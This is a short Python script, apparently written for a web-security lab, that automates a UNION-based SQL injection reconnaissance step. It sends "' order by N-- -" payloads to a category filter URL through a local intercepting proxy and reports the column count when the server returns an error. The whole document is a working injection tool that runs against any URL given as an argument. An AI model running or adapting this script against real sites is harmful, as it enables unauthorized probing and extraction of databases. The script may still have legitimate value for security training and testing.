import requests
import sys
import urllib3
import urllib
from bs4 import BeautifulSoup
import re
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

proxies={'http':'http://127.0.0.1:8080','https':'http://127.0.0.1:8080'}

def sqli_num_columns(s,url):
	path="/filter?category=Accessories"
	for i in range(1,10):
		payload=f"' order by {i}-- -"
		payload_enc=urllib.parse.quote(payload)
		print(payload_enc)
		r=s.get(url+path+payload_enc,verify=False,proxies=proxies)
		if "500" in str(r.status_code):
			print(f"[+] Congratulations Sqli payload was successful and the number of columns is {i-1}")
			break
		else:
			print(f"[+] {i} is the current value of columns")

if __name__ == "__main__":
	if len(sys.argv) != 2:
		print(f"[-] Usage python3 {sys.argv} https://vlunerablewebsite.com")
		sys.exit(-1)
	url=sys.argv[1].rstrip("/")
	s=requests.Session()
	sqli_num_columns(s,url)
